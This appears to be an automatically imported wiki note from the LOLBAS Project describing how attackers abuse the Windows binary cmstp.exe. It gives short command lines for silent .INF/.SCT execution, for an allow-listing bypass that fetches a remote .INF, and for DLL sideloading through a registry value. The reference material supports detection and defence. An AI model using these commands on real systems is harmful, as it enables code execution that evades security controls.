---
title: "Cmstp.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, execute]
---
# Cmstp.exe

Installs or removes a Connection Manager service profile.

## How attackers use it
- **Execute** (T1218.003): Silently installs a specially formatted local .INF without creating a desktop icon. The .INF file contains a UnRegisterOCXSection section which executes a .SCT file using scrobj.dll.
  `cmstp.exe /ni /s {PATH_ABSOLUTE:.inf}`
- **AWL Bypass** (T1218.003): Silently installs a specially formatted remote .INF without creating a desktop icon. The .INF file contains a UnRegisterOCXSection section which executes a .SCT file using scrobj.dll.
  `cmstp.exe /ni /s {REMOTEURL:.inf}`
- **Execute** (T1218.003): cmstp.exe reads the `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\cmmgr32.exe\CmstpExtensionDll` registry value and passes its data directly to `LoadLibrary`. By modifying this registry key and setting it to an attack-controlled DLL, this will sideload the DLL via `cmstp.exe`.
  `cmstp.exe /nf`

## Normal locations
- `C:\Windows\System32\cmstp.exe`
- `C:\Windows\SysWOW64\cmstp.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
